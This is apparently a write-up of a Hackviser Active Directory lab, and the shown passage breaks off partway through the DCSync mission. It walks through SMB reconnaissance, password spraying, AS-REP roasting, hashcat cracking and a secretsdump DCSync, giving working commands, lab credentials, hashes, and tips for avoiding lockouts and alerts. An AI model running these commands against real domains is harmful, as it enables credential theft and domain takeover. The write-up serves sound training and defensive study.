# Hackviser ZX305-SC0-004 — SMB & Active Directory Analysis Lab

**Platform:** Hackviser  
**Type:** Analysis Lab (7 Missions)  
**Target:** Domain Controller at 54.78.151.69  
**Domain:** securityplus.local  
**OS:** Windows Server 2022 Build 20348  
**Hostname:** EC2AMAZ-NG953DK  
**Date Completed:** 2026-12-30  

---

## Summary

This lab is a comprehensive, 7-mission guided exercise covering the most critical Active Directory attack techniques encountered in real-world penetration testing engagements. It targets a fully functional Windows Server 2022 Domain Controller running core AD services (SMB, LDAP, Kerberos, DNS). The missions progress methodically from passive SMB reconnaissance and domain discovery, through credential attacks (password spraying, AS-REP Roasting), to the most devastating AD attack — DCSync — and culminate with a Pass-the-Hash lateral movement to access the Domain Controller's filesystem.

This lab is directly relevant to anyone preparing for OSCP, CRTP (Certified Red Team Professional), or working in a SOC/blue team role. Every technique demonstrated here — from password spraying to DCSync — is observed in real-world breaches. The 2024 Verizon DBIR reports that over 80% of hacking-related breaches involve stolen or brute-forced credentials, and Active Directory is the backbone of authentication in most enterprise environments. Understanding these attack paths is essential for both offensive security professionals (to identify and exploit weaknesses) and defensive analysts (to build detection rules and incident response playbooks).

**Skill level required:** Intermediate. Familiarity with basic networking (TCP/IP, DNS), Linux command line, and foundational knowledge of Windows authentication concepts is assumed.

---

## Attack Chain

```
┌─────────────────────────────────────────────────────────────────────┐
│                    HACKVISER ZX305-SC0-004                          │
│                   FULL ATTACK CHAIN DIAGRAM                        │
└─────────────────────────────────────────────────────────────────────┘

[Mission 1: Reconnaissance]
│
├── nxc smb 54.78.151.69
│   ├── Domain: securityplus.local
│   ├── Hostname: EC2AMAZ-NG953DK
│   ├── OS: Windows Server 2022 Build 20348
│   ├── SMB Signing: True (no relay attacks)
│   └── Null Auth: True (anonymous enumeration possible)
│
▼
[Mission 2: Time Synchronization Analysis]
│
├── nmap -sC -sV -p 88 54.78.151.69
│   ├── Port 88/tcp: Kerberos
│   └── server time: 2026-12-30 15:38:44Z
│
▼
[Mission 3: Credential Attack — Password Spraying]
│
├── nxc smb 54.78.151.69 -u user.lst -p pass.lst --continue-on-success
│   └── VALID CREDS: EvanO:123456
│
▼
[Mission 4: Domain Enumeration with Valid Credentials]
│
├── nxc ldap 54.78.151.69 -u EvanO -p 123456 --groups
│   ├── Domain Admins: 2 members
│   ├── helpdesk: 8 members
│   ├── security: 7 members
│   └── marketing: 15 members  ◄── Answer
│
▼
[Mission 5: Kerberos Pre-Auth Vulnerability]
│
├── impacket-GetNPUsers securityplus.local/EvanO:123456 -request
│   ├── RubyL: DONT_REQUIRE_PREAUTH set
│   └── AS-REP hash captured: $krb5asrep$23$RubyL@...
│
▼
[Mission 6: Privilege Escalation to Domain Admin]
│
├── hashcat -m 18200 hash.txt rockyou.txt
│   └── Cracked: RubyL:Junior@last2
│
├── nxc ldap --admin-count
│   └── RubyL has adminCount=1 (privileged!)
│
├── impacket-secretsdump -just-dc-user Administrator
│   ├── LOCAL SAM hash: 9082b9fc61a3a3df41627a59561e6e56  ✗ WRONG
│   └── DOMAIN hash:    05ea25098d1b3bf62d7b321d03235a52  ✓ CORRECT
│
▼
[Mission 7: Lateral Movement — Pass-the-Hash]
│
├── impacket-smbclient Administrator@54.78.151.69 -hashes ...
│   ├── shares → use C$
│   └── cat passwords.txt → 5 service credentials found
│
▼
[LAB COMPLETE — All 7 missions solved]
```

---

## Background Knowledge

### Active Directory (AD)

Active Directory is Microsoft's directory service for Windows domain networks. It has been included in most Windows Server operating systems since Windows 2000. AD stores information about members of the domain — including users, groups, computers, and other resources — and provides authentication and authorization services. It uses a hierarchical structure of domains, trees, and forests.

**Why it matters for penetration testing:**
- AD is deployed in over 90% of Fortune 1000 companies
- A single compromised domain account can cascade into full domain compromise
- AD's trust model means that compromising one part often enables access to the rest
- Domain Controllers (DCs) are high-value targets — they store all domain password hashes in the NTDS.DIT database
- Group Policy Objects (GPOs) pushed from DCs can execute code on every domain-joined machine

**Key AD components:**
| Component | Description |
|-----------|-------------|
| Domain Controller (DC) | Server that authenticates users and responds to security requests |
| NTDS.DIT | Database file on DCs storing all AD data, including password hashes |
| SYSVOL | Shared folder replicated between DCs, containing GPOs and logon scripts |
| Global Catalog | Partial read-only copy of all objects in the forest |
| Organizational Unit (OU) | Container for organizing users, groups, and computers |
| Group Policy Object (GPO) | Policy settings applied to OUs for configuration management |

### SMB (Server Message Block) Protocol

SMB is a network file-sharing protocol that allows applications to read and write to files and request services from server programs in a network. In the context of Active Directory, SMB is fundamental — it's used for file sharing, printer sharing, remote administration, and inter-process communication.

**SMB Versions:**
| Version | Introduced | Key Features |
|---------|-----------|--------------|
| SMBv1 | Windows 2000 | Legacy, insecure, vulnerable to EternalBlue (MS17-010) |
| SMBv2 | Windows Vista/2008 | Improved performance, reduced chattiness |
| SMBv2.1 | Windows 7/2008R2 | Opportunistic locking improvements |
| SMBv3 | Windows 8/2012 | Encryption, multichannel, transparent failover |
| SMBv3.1.1 | Windows 10/2016 | Pre-authentication integrity, encryption negotiation |

**Ports:**
- **TCP 445** — Direct SMB over TCP (modern, default)
- **TCP 139** — SMB over NetBIOS Session Service (legacy)
- **UDP 137** — NetBIOS Name Service
- **UDP 138** — NetBIOS Datagram Service

**SMB Signing:**
SMB signing is a security feature that uses digital signatures to ensure the authenticity and integrity of SMB packets. When enabled:
- Each SMB packet includes a cryptographic signature
- The receiver validates the signature against the shared session key
- **Prevents SMB relay attacks** — an attacker intercepting and forwarding packets cannot forge valid signatures
- **Does NOT prevent Pass-the-Hash** — PtH establishes its own legitimate session with a valid hash
- Domain Controllers have SMB signing **required** by default (Group Policy: "Microsoft network server: Digitally sign communications (always)")
- Workstations have SMB signing **enabled but not required** by default

### LDAP (Lightweight Directory Access Protocol)

LDAP is the protocol used to query and modify directory services like Active Directory. It operates on **TCP port 389** (plaintext) and **TCP port 636** (LDAPS, encrypted with TLS). The Global Catalog uses **TCP 3268** (plaintext) and **TCP 3269** (LDAPS).

**How AD uses LDAP:**
- All directory queries (user lookups, group membership checks, authentication) go through LDAP
- Applications authenticate against AD using LDAP bind operations
- LDAP queries use a specific filter syntax: `(&(objectClass=user)(sAMAccountName=john))`
- The directory tree is organized by Distinguished Names (DNs): `CN=John,OU=Users,DC=domain,DC=local`

**Key LDAP attributes for penetration testing:**
| Attribute | Description | Pentest Relevance |
|-----------|-------------|-------------------|
| `sAMAccountName` | Logon name (pre-Windows 2000) | Username enumeration |
| `userAccountControl` | Flags controlling account behavior | DONT_REQUIRE_PREAUTH (AS-REP Roasting) |
| `adminCount` | Set to 1 for protected accounts | Identifies high-value targets |
| `memberOf` | Group memberships | Privilege mapping |
| `servicePrincipalName` | SPNs for Kerberoasting | Service account targeting |
| `msDS-AllowedToDelegateTo` | Delegation targets | Delegation attacks |
| `pwdLastSet` | Last password change timestamp | Password age analysis |

### Kerberos Authentication Protocol

Kerberos is the default authentication protocol in Active Directory environments, operating on **TCP/UDP port 88**. Named after the three-headed dog of Greek mythology, it involves three parties: the client, the server (service), and the Key Distribution Center (KDC, which runs on the Domain Controller).

**Kerberos Authentication Flow:**

```
Client                          KDC (DC)                        Service
  │                               │                               │
  │  1. AS-REQ (username +        │                               │
  │     encrypted timestamp)      │                               │
  │──────────────────────────────>│                               │
  │                               │                               │
  │  2. AS-REP (TGT + session    │                               │
  │     key, encrypted with       │                               │
  │     user's password hash)     │                               │
  │<──────────────────────────────│                               │
  │                               │                               │
  │  3. TGS-REQ (TGT +           │                               │
  │     requested service SPN)    │                               │
  │──────────────────────────────>│                               │
  │                               │                               │
  │  4. TGS-REP (Service Ticket  │                               │
  │     encrypted with service's  │                               │
  │     password hash)            │                               │
  │<──────────────────────────────│                               │
  │                               │                               │
  │  5. AP-REQ (Service Ticket)                                   │
  │──────────────────────────────────────────────────────────────>│
  │                                                               │
  │  6. AP-REP (optional mutual                                   │
  │     authentication)                                           │
  │<──────────────────────────────────────────────────────────────│
```

**Key Kerberos Concepts:**
- **TGT (Ticket-Granting Ticket):** Issued by the AS (Authentication Service) after successful authentication. Encrypted with the KRBTGT account's password hash. Valid for 10 hours by default.
- **TGS (Ticket-Granting Service):** Issues service tickets when presented with a valid TGT.
- **Service Ticket:** Grants access to a specific service. Encrypted with the service account's password hash.
- **Pre-authentication:** In step 1, the client must encrypt a timestamp with their password hash to prove identity. This prevents offline brute-forcing of the AS-REP. When this is disabled (DONT_REQUIRE_PREAUTH), AS-REP Roasting becomes possible.
- **Clock tolerance:** Kerberos requires that client and server clocks be within **5 minutes** of each other (configurable). Outside this window, authentication fails with KRB5KRB_AP_ERR_SKEW.

**Kerberos Attack Techniques:**
| Attack | Requirement | Description |
|--------|-------------|-------------|
| AS-REP Roasting | Account with DONT_REQUIRE_PREAUTH | Request TGT without pre-auth, crack offline |
| Kerberoasting | Any domain user | Request service ticket for SPN, crack offline |
| Golden Ticket | KRBTGT hash | Forge TGTs for any user, persist indefinitely |
| Silver Ticket | Service account hash | Forge service ticket for specific service |
| Pass-the-Ticket | Stolen ticket from memory | Reuse Kerberos tickets from another session |

### NTLM (NT LAN Manager) Authentication

NTLM is the older authentication protocol in Windows, predating Kerberos. While Kerberos is preferred in AD environments, NTLM is still used as a fallback and in several scenarios:

**When NTLM is used instead of Kerberos:**
- Connecting to a host by IP address instead of hostname (Kerberos requires SPNs which are hostname-based)
- Connecting to a host outside the domain or in an untrusted forest
- When Kerberos is unavailable (port 88 blocked, DC unreachable)
- Legacy applications that only support NTLM
- Local account authentication (non-domain accounts)

**NTLM Authentication Flow (Challenge-Response):**
```
Client                          Server
  │                               │
  │  1. NEGOTIATE message         │
  │──────────────────────────────>│
  │                               │
  │  2. CHALLENGE (8-byte nonce)  │
  │<──────────────────────────────│
  │                               │
  │  3. AUTHENTICATE              │
  │  (NTLM response = hash of    │
  │   password hash + challenge)  │
  │──────────────────────────────>│
  │                               │
  │  Server verifies with DC      │
  │  or local SAM database        │
```

**NTLM Hash Format:**
```
username:RID:LM_HASH:NT_HASH:::
Administrator:500:aad3b435b51404eeaad3b435b51404ee:05ea25098d1b3bf62d7b321d03235a52:::
                   └── LM hash (empty/disabled)      └── NT hash (MD4 of UTF-16LE password)
```

The NT hash is computed as `MD4(UTF-16-LE(password))`. It is NOT salted, which means identical passwords produce identical hashes, and rainbow table attacks are possible. The LM hash is disabled by default on modern Windows (shown as `aad3b435b51404eeaad3b435b51404ee`, which is the hash of an empty string).

---

## Mission 1/7 — Domain Discovery

**Objective:** Find the domain name of the target.

### About NetExec (nxc)

NetExec (nxc) is the successor to CrackMapExec (CME), which was the de-facto standard for Windows/AD network penetration testing. CME was archived in late 2023 and development moved to NetExec. It is a Swiss army knife for pentesting Windows/AD environments, supporting multiple protocols:

| Protocol | Port | Use Cases |
|----------|------|-----------|
| SMB | 445 | Enumeration, authentication, file access, command execution |
| LDAP | 389/636 | Directory queries, user/group enumeration |
| WinRM | 5985/5986 | Remote command execution (PowerShell Remoting) |
| RDP | 3389 | Remote desktop authentication testing |
| SSH | 22 | Linux/network device testing |
| MSSQL | 1433 | Database authentication and query execution |
| FTP | 21 | FTP authentication testing |
| WMI | 135 | Windows Management Instrumentation |

### Command and Output Analysis

```bash
nxc smb 54.78.151.69
```

This command connects to the target's SMB service (port 445) with **no credentials** (null session) and retrieves basic information about the host.

Output:
```
SMB  54.78.151.69  445  EC2AMAZ-NG953DK  [*] Windows Server 2022 Build 20348 x64
     (name:EC2AMAZ-NG953DK) (domain:securityplus.local) (signing:True) (SMBv1:None)
```

**Output field-by-field breakdown:**

| Field | Value | Meaning |
|-------|-------|---------|
| `SMB` | Protocol identifier | We connected via SMB |
| `54.78.151.69` | Target IP | The host we scanned |
| `445` | Port | Standard SMB port |
| `EC2AMAZ-NG953DK` | NetBIOS hostname | Computer name in the domain; "EC2AMAZ" prefix indicates AWS EC2 instance |
| `Windows Server 2022 Build 20348` | OS version | Full Windows version; Build 20348 is the RTM build of Server 2022 |
| `x64` | Architecture | 64-bit operating system |
| `name:EC2AMAZ-NG953DK` | NetBIOS name | Same as hostname, confirms the NetBIOS registration |
| `domain:securityplus.local` | AD domain | The Active Directory domain this DC serves |
| `signing:True` | SMB signing status | **Signing is required** — NTLM relay attacks like ntlmrelayx will not work against this host |
| `SMBv1:None` | SMBv1 status | SMBv1 is not enabled — EternalBlue (MS17-010) is not applicable |

### Why SMB Signing Matters

When SMB signing is **True (required)**:
- Every SMB packet is digitally signed with a key derived from the session
- An attacker performing a Man-in-the-Middle attack **cannot relay** captured NTLM authentication to this host
- Tools like `ntlmrelayx` and `Responder` (in relay mode) will fail against this target
- This is the default and expected configuration for Domain Controllers

When SMB signing is **False (not required)**:
- Packets are not signed, or signing is optional
- **NTLM relay attacks become possible** — an attacker can capture an NTLM authentication attempt and relay it to this host
- Workstations commonly have signing not required, making them relay targets

### Null Authentication

The fact that nxc retrieved domain information without supplying credentials means **null authentication** (also called anonymous logon or null session) is permitted. This allows:
- Domain name discovery
- OS version identification
- Share enumeration (sometimes)
- User/group enumeration (depending on configuration)

In hardened environments, null sessions are disabled via Group Policy: "Network access: Restrict anonymous access to Named Pipes and Shares" and "Network access: Do not allow anonymous enumeration of SAM accounts."

**Answer:** `securityplus.local`

---

## Mission 2/7 — Server Time Discovery

**Objective:** Identify the TCP port that reveals the server time.

### Why Server Time Matters

Server time is critical in Active Directory environments because of **Kerberos clock skew tolerance**. By default, Kerberos authentication requires the time difference between the client and the KDC (Domain Controller) to be **within 5 minutes** (configurable via Group Policy: "Maximum tolerance for computer clock synchronization").

If the clock difference exceeds this threshold:
- `KRB5KRB_AP_ERR_SKEW` error is returned
- Authentication fails completely
- All Kerberos-based operations fail (login, service access, GPO application)

**Attacker implications:**
- Before running Kerberos-based attacks (AS-REP Roasting, Kerberoasting, Golden/Silver Tickets), you must ensure your attack machine's clock is synchronized with the DC
- Use `ntpdate <DC_IP>` or `faketime` to synchronize
- Clock skew can also be **weaponized** — if an attacker can modify a machine's clock (via NTP poisoning or admin access), they can deny Kerberos authentication to that machine

### Port 88 — Kerberos

```bash
nmap -sC -sV -p 88 54.78.151.69
```

This command runs nmap's default scripts (`-sC`) and version detection (`-sV`) against port 88 (Kerberos).

Output:
```
PORT   STATE SERVICE VERSION
88/tcp open  kerberos-sec  Microsoft Windows Kerberos
| krb5-enum-users:
|   Discovered Kerberos principals
|_    server time: 2026-12-30 15:38:44Z
```

**What nmap scripts reveal on port 88:**
- `krb5-enum-users` — Attempts to enumerate valid usernames via Kerberos (uses AS-REQ responses to determine if a username exists)
- `server time` — The KDC's current time, extracted from the Kerberos response
- The service is identified as `Microsoft Windows Kerberos`, confirming this is a Windows Domain Controller

### Kerberos Time vs SMB Time

Both port 88 (Kerberos) and port 445 (SMB) can reveal the server's time, but they do so differently:

| Aspect | Port 88 (Kerberos) | Port 445 (SMB) |
|--------|-------------------|----------------|
| NSE Script | `krb5-enum-users` | `smb2-time` |
| Output Label | `server time:` | `date:` |
| Protocol | Kerberos AS-REP | SMB2 Negotiate |
| Accuracy | High (Kerberos relies on precise time) | High |
| Additional Info | Kerberos principals | Start date (when server booted) |

The lab expected **port 88** as the answer because the `server time:` label appears explicitly in the Kerberos nmap script output with the `-sC` flag. Port 445's `smb2-time` script shows time under a different label (`date:`).

### Clock Skew Attacks

An attacker who can influence NTP traffic can cause Kerberos authentication failures across a domain:
1. **NTP amplification** — Flood the NTP server to make it unavailable
2. **NTP spoofing** — Send forged NTP responses to change a machine's clock
3. **Man-in-the-Middle NTP** — Intercept and modify NTP traffic in transit

Detection: Monitor for NTP anomalies, sudden clock changes (Windows Event ID 1), and Kerberos skew errors (Event ID 4771 with failure code 0x18).

**Answer:** `88`

---

## Mission 3/7 — Weak Password Audit

**Objective:** Find a user with a weak password using the provided user and password lists.

### Password Spraying vs Brute Force vs Credential Stuffing

| Technique | Approach | Risk | Use Case |
|-----------|----------|------|----------|
| **Brute Force** | Many passwords against ONE account | High lockout risk | Single target, no lockout policy |
| **Password Spraying** | ONE password against MANY accounts | Low lockout risk | AD environments with lockout policies |
| **Credential Stuffing** | Known username:password pairs from breaches | Moderate | Post-breach, password reuse detection |

**Password spraying** is the preferred technique in Active Directory environments because:
1. Most organizations enforce account lockout policies (e.g., lock after 5 failed attempts within 30 minutes)
2. Spraying tries one password across all users, then waits, then tries the next password
3. This keeps the failed attempt count per account low, avoiding lockouts
4. Statistically, in a large organization, at least one user will have a weak password

### The Command

```bash
nxc smb 54.78.151.69 -u user.lst -p pass.lst -d securityplus.local --continue-on-success
```

**Parameter breakdown:**
| Parameter | Meaning |
|-----------|---------|
| `smb` | Use SMB protocol for authentication |
| `54.78.151.69` | Target DC |
| `-u user.lst` | File containing usernames to test |
| `-p pass.lst` | File containing passwords to test |
| `-d securityplus.local` | Domain to authenticate against |
| `--continue-on-success` | **Critical flag** — Don't stop after finding the first valid pair |

### Why --continue-on-success Matters

By default, nxc stops at the first successful authentication. This is a problem because:
- You miss other valid credentials that might have higher privileges
- In a real engagement, you want **all** valid credentials to map the full attack surface
- A low-privilege account found first might not be useful, while a Domain Admin credential found later would be

### Account Lockout Policies

Before spraying in a real engagement, **always check the lockout policy first** to avoid locking out accounts:

```bash
# With valid credentials
nxc smb 54.78.151.69 -u EvanO -p 123456 -d securityplus.local --pass-pol

# Or via rpcclient
rpcclient -U 'securityplus.local/EvanO%123456' 54.78.151.69 -c "getdompwinfo"

# Or via LDAP
ldapsearch -x -H ldap://54.78.151.69 -D "EvanO@securityplus.local" -w "123456" \
  -b "DC=securityplus,DC=local" "(objectClass=domainDNS)" lockoutThreshold lockoutDuration
```

**Key policy attributes:**
| Attribute | Description | Safe Spraying Guidance |
|-----------|-------------|----------------------|
| `lockoutThreshold` | Failed attempts before lockout | Stay 2-3 attempts below this |
| `lockoutDuration` | Minutes until auto-unlock | Wait at least this long between rounds |
| `lockOutObservationWindow` | Minutes before counter resets | Your spray interval should exceed this |

### Best Practices for Password Spraying

1. **Check the lockout policy first** (see above)
2. **Start with the most common passwords:**
   - `Password1`, `Password1!`, `P@ssw0rd`, `Welcome1`
   - Seasonal: `Summer2026!`, `Winter2026!`
   - Company name + year: `SecurityPlus2026!`
   - `123456`, `password`, `qwerty`
3. **Time your sprays** — Wait the lockout observation window between each password
4. **Log everything** — Keep records for the engagement report
5. **Use jitter** — Add random delays between attempts to avoid triggering IDS/SIEM alerts

### Tool Comparison for Password Spraying

| Tool | Protocol Support | Speed | Notes |
|------|-----------------|-------|-------|
| **nxc (NetExec)** | SMB, LDAP, WinRM, RDP, SSH, MSSQL | Fast | Best for AD; replaced CrackMapExec |
| **Hydra** | 50+ protocols | Very fast | General-purpose; aggressive, high detection risk |
| **Medusa** | Multiple | Fast | Parallel; good for non-AD services |
| **Spray** | SMB | Moderate | Purpose-built for AD password spraying |
| **Ruler** | Exchange/MAPI | Moderate | Exchange-specific; bypasses some detections |
| **Kerbrute** | Kerberos (port 88) | Very fast | Does not generate Windows logon events (4625) |

### Output

```
SMB  54.78.151.69  445  EC2AMAZ-NG953DK  [+] securityplus.local\EvanO:123456
```

The `[+]` symbol indicates a successful authentication. The credential `EvanO:123456` is valid.

**Notable observations:**
- `123456` is the 1st most common password globally (NordPass 2024 report)
- This demonstrates why password complexity policies are essential
- In a real environment, this would likely trigger alerts if login monitoring is in place

**Answer:** `EvanO` (password: `123456`)

---

## Mission 4/7 — Group Membership Count

**Objective:** Count the members of the Marketing group.

### LDAP vs SMB for Group Queries

In older versions of CrackMapExec and early NetExec, the `--groups` flag worked with both `smb` and `ldap` protocols. In newer versions of NetExec, protocol-specific flags have been reorganized:

| Flag | Old (CME/early nxc) | Current (nxc) |
|------|---------------------|---------------|
| `--groups` | `nxc smb` | `nxc ldap` only |
| `--users` | `nxc smb` | Both `smb` and `ldap` |
| `--admin-count` | N/A | `nxc ldap` only |

The rationale: LDAP is the proper protocol for directory queries. SMB-based enumeration was a legacy approach that relied on RPC calls tunneled over SMB, which was less efficient and more restricted.

### The Command

```bash
nxc ldap 54.78.151.69 -u EvanO -p 123456 -d securityplus.local --groups
```

This queries the Domain Controller via LDAP using EvanO's credentials to enumerate all groups and their member counts.

### Results

| Group | Members | Description |
|-------|---------|-------------|
| Domain Admins | 2 | Full control over the domain |
| helpdesk | 8 | First-line IT support |
| security | 7 | Security team |
| **marketing** | **15** | Marketing department |

### Verification with rpcclient

rpcclient is a command-line tool from the Samba suite that communicates with Windows systems over Microsoft RPC (Remote Procedure Call) over SMB. It's useful for:
- User and group enumeration
- SID resolution
- Domain information queries
- Share enumeration

```bash
rpcclient -U 'securityplus.local/EvanO%123456' 54.78.151.69 -c "enumdomgroups"
```

This lists all domain groups with their RIDs (Relative IDs). To get members of a specific group:

```bash
# Get the RID of the marketing group from enumdomgroups output
rpcclient -U 'securityplus.local/EvanO%123456' 54.78.151.69 -c "querygroupmem <marketing_RID>"
```

### Important AD Groups for Penetration Testing

| Group | Privileges | Pentest Relevance |
|-------|-----------|-------------------|
| **Domain Admins** | Full control over all domain-joined systems | Ultimate target; DCSync, GPO abuse |
| **Enterprise Admins** | Full control across entire forest | Cross-domain attacks |
| **Schema Admins** | Can modify the AD schema | Persistence via schema modification |
| **Backup Operators** | Can backup/restore any file | Read NTDS.DIT, SAM database |
| **Account Operators** | Can create/modify non-admin accounts | Create new accounts for persistence |
| **Server Operators** | Can manage DCs (services, shares, backup) | Service abuse, DLL hijacking |
| **Print Operators** | Can load drivers on DCs | Malicious driver loading |
| **DNS Admins** | Can manage DNS | DLL injection via dnscmd (CVE) |
| **Group Policy Creator Owners** | Can create GPOs | Malicious GPO deployment |

### BloodHound for Deeper Analysis

In a real engagement, after obtaining valid credentials, you would run **BloodHound** (or its newer version, BloodHound CE) to map all relationships in the domain:

```bash
# Collect data with BloodHound's ingestor
bloodhound-python -u EvanO -p 123456 -d securityplus.local -ns 54.78.151.69 -c All

# Or use SharpHound (from a Windows host)
.\SharpHound.exe -c All -d securityplus.local
```

BloodHound visualizes attack paths from any compromised user to Domain Admin, showing:
- Group memberships (direct and nested)
- Local admin relationships
- Session data
- ACL-based attack paths (GenericAll, WriteDACL, ForceChangePassword, etc.)
- Kerberos delegation relationships

**Answer:** `15`

---

## Mission 5/7 — Kerberos Pre-Authentication Vulnerability

**Objective:** Find a user vulnerable to AS-REP Roasting.

### What is AS-REP Roasting?

AS-REP Roasting exploits Active Directory accounts that have the **"Do not require Kerberos preauthentication"** (`DONT_REQUIRE_PREAUTH`) User Account Control (UAC) flag set.

**Normal Kerberos Authentication (Step 1 — AS-REQ):**
1. Client sends AS-REQ with username + **encrypted timestamp** (encrypted with user's password hash)
2. KDC decrypts the timestamp using the stored password hash
3. If the timestamp is valid (within 5 minutes of server time), the KDC issues a TGT
4. The TGT is encrypted with the KRBTGT account's hash and includes a session key encrypted with the user's password hash

**When DONT_REQUIRE_PREAUTH is set:**
1. Client sends AS-REQ with **only the username** (no encrypted timestamp)
2. KDC **does not verify the requester's identity** and issues the AS-REP
3. The AS-REP contains a portion encrypted with the user's password hash
4. An attacker can capture this response and **crack the password offline** without any interaction with the DC

**Why is this flag ever set?**
- Legacy applications that don't support pre-authentication
- Misconfiguration during AD setup
- Some third-party Kerberos implementations that are incompatible with pre-auth
- It should **never** be set on production accounts without a compelling reason

### The Command

```bash
impacket-GetNPUsers securityplus.local/EvanO:123456 -dc-ip 54.78.151.69 -request
```

**Parameter breakdown:**
| Parameter | Meaning |
|-----------|---------|
| `securityplus.local/EvanO:123456` | Authenticated mode — uses EvanO's credentials to query the domain |
| `-dc-ip 54.78.151.69` | IP address of the Domain Controller |
| `-request` | Actually request the AS-REP hash (not just list vulnerable users) |

### Authenticated vs Unauthenticated Mode

| Mode | Command | How It Works | Pros | Cons |
|------|---------|-------------|------|------|
| **Unauthenticated** | `impacket-GetNPUsers domain/ -usersfile users.txt -dc-ip DC` | Sends AS-REQ for each username in the file | No credentials needed | Only checks users you supply; misses unknown accounts |
| **Authenticated** | `impacket-GetNPUsers domain/user:pass -dc-ip DC -request` | Queries LDAP for all users with DONT_REQUIRE_PREAUTH, then requests AS-REP | Finds ALL vulnerable accounts in the entire domain | Requires valid credentials |

Authenticated mode is **always preferred** when you have credentials because it queries the entire domain via LDAP for accounts with the UAC flag set, discovering users that might not be in your wordlist.

### Output

```
Name   MemberOf                                        PasswordLastSet             UAC
-----  ----------------------------------------------  --------------------------  --------
RubyL  CN=marketing,CN=Users,DC=securityplus,DC=local  2026-12-30 10:38:44.221868  0x410200

$krb5asrep$23$RubyL@SECURITYPLUS.LOCAL:13b10288c2e59ef2...
```

**Analysis:**
- **RubyL** has `DONT_REQUIRE_PREAUTH` set (indicated by UAC flag `0x410200`)
- RubyL is a member of the **marketing** group
- The `$krb5asrep$23$` hash was captured and can be cracked offline

### AS-REP Hash Structure

```
$krb5asrep$23$RubyL@SECURITYPLUS.LOCAL:<salt>$<encrypted_data>
         │   │                          │      │
         │   │                          │      └── Encrypted part (RC4-HMAC with user's NT hash)
         │   │                          └── 24-byte salt from the AS-REP
         │   └── username@REALM
         └── etype 23 = RC4-HMAC (uses NT hash as key)
```

### Cracking the Hash

**Hashcat (GPU-accelerated):**
```bash
hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt
```
- Mode `18200` = Kerberos 5, etype 23, AS-REP

**John the Ripper (alternative):**
```bash
john hash.txt --wordlist=/usr/share/wordlists/rockyou.txt --format=krb5asrep
```

### Mitigation

To find and fix accounts with DONT_REQUIRE_PREAUTH:

**PowerShell (on a Domain Controller):**
```powershell
# Find all accounts with the flag set
Get-ADUser -Filter {DoesNotRequirePreAuth -eq $true} -Properties DoesNotRequirePreAuth

# Remove the flag
Set-ADAccountControl -Identity RubyL -DoesNotRequirePreAuth $false
```

**LDAP query:**
```
(&(objectClass=user)(userAccountControl:1.2.840.113556.1.4.803:=4194304))
```
The value `4194304` (0x400000) is the `DONT_REQUIRE_PREAUTH` flag in the UAC bitmask.

**Answer:** `RubyL`

---

## Mission 6/7 — Domain Administrator Hash Extraction

**Objective:** Identify the high-privilege account and extract the Administrator NTLM hash.

### Step 1 — Crack the AS-REP Hash

```bash
hashcat -m 18200 hash.txt /usr/share/wordlists/rockyou.txt
```

Result: `RubyL:Junior@last2`

The password was cracked in under 1 second, demonstrating the weakness of human-chosen passwords even with some complexity (`Junior@last2` has uppercase, special character, and numbers but is still based on a common word pattern).

### Step 2 — Identify Privileged Accounts via adminCount

```bash
nxc ldap 54.78.151.69 -u EvanO -p 123456 -d securityplus.local --admin-count
```

Output:
```
Administrator
krbtgt
RubyL          ← adminCount=1, privileged account!
```

### Understanding adminCount and SDProp

The `adminCount` attribute is managed by the **Security Descriptor Propagator** (SDProp) process, which runs every 60 minutes on the PDC Emulator:

1. SDProp examines all members of **protected groups** (Domain Admins, Enterprise Admins, Schema Admins, Backup Operators, Account Operators, Server Operators, Print Operators, Replicator, and the Domain Controllers group)
2. For any user in these groups, SDProp sets `adminCount=1` and replaces the object's ACL with the ACL from the **AdminSDHolder** container
3. **Important caveat:** When a user is **removed** from a protected group, `adminCount` is **NOT automatically reset** to 0. This means `adminCount=1` indicates the account **is or was** in a protected group
4. This "orphaned adminCount" is a known AD issue — sysadmins must manually reset it, and many don't

**Why RubyL having adminCount=1 matters:**
- RubyL currently has the privileges of a protected group member
- Since RubyL's password was cracked (`Junior@last2`), we can use their account for privileged operations
- Specifically, if RubyL has **Replicating Directory Changes** and **Replicating Directory Changes All** rights, DCSync is possible

### Step 3 — DCSync Attack

#### What is DCSync?

DCSync is a technique that abuses Active Directory's legitimate replication protocol to extract password hashes from the Domain Controller. In a real AD forest, multiple DCs replicate data between each other using the **Directory Replication Service Remote Protocol (MS-DRSR)**, which uses the **DRSUAPI** RPC interface.

**How DCSync works technically:**
1. The attacker uses an account with replication privileges
2. The attacker's tool (secretsdump, mimikatz) calls the `DRSGetNCChanges` function via DRSUAPI
3. The DC responds as if speaking to another DC, sending the requested account's password data
4. The attacker receives the NTLM hash (and other credential material) without touching the NTDS.DIT file

**Required permissions for DCSync:**
| Permission | DN | Description |
|-----------|-----|-------------|
| Replicating Directory Changes | Domain root | Required to initiate replication |
| Replicating Directory Changes All | Domain root | Required to replicate secret data (password hashes) |
| Replicating Directory Changes in Filtered Set | Domain root | Optional; for read-only DC replication |

By default, these permissions are held by: Domain Admins, Enterprise Admins, Domain Controllers, and the SYSTEM account.

#### The Command

```bash
impacket-secretsdump securityplus.local/RubyL:'Junior@last2'@54.78.151.69 -just-dc-user Administrator
```

**Parameter breakdown:**
| Parameter | Meaning |
|-----------|---------|
| `securityplus.local/RubyL:'Junior@last2'` | Authenticate as RubyL with cracked password |
| `@54.78.151.69` | Target DC |
| `-just-dc-user Administrator` | **Only** retrieve the Administrator account via DCSync (DRSUAPI) |

#### Output

```
[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
[*] Using the DRSUAPI method to get NTDS.DIT secrets
Administrator:500:aad3b435b51404eeaad3b435b51404ee:05ea25098d1b3bf62d7b321d03235a52:::
```

**Hash breakdown:**
```
Administrator : 500 : aad3b435b51404eeaad3b435b51404ee : 05ea25098d1b3bf62d7b321d03235a52
│               │     │                                    │
│               │     │                                    └── NT hash (the actual password hash)
│               │     └── LM hash (disabled; this is the empty LM hash)
│               └── RID 500 (built-in Administrator RID)
└── Account name
```

### Critical Distinction: Local SAM Hash vs Domain Hash

This was the most important lesson in this mission. Running `secretsdump` **without** the `-just-dc-user` flag first dumps the **local SAM hashes** before performing DCSync:

```
[*] Dumping local SAM hashes (uid:rid:lmhash:nthash)
Administrator:500:aad3b435b51404eeaad3b435b51404ee:9082b9fc61a3a3df41627a59561e6e56:::
                                                    └── LOCAL SAM hash

[*] Dumping Domain Credentials (domain\uid:rid:lmhash:nthash)
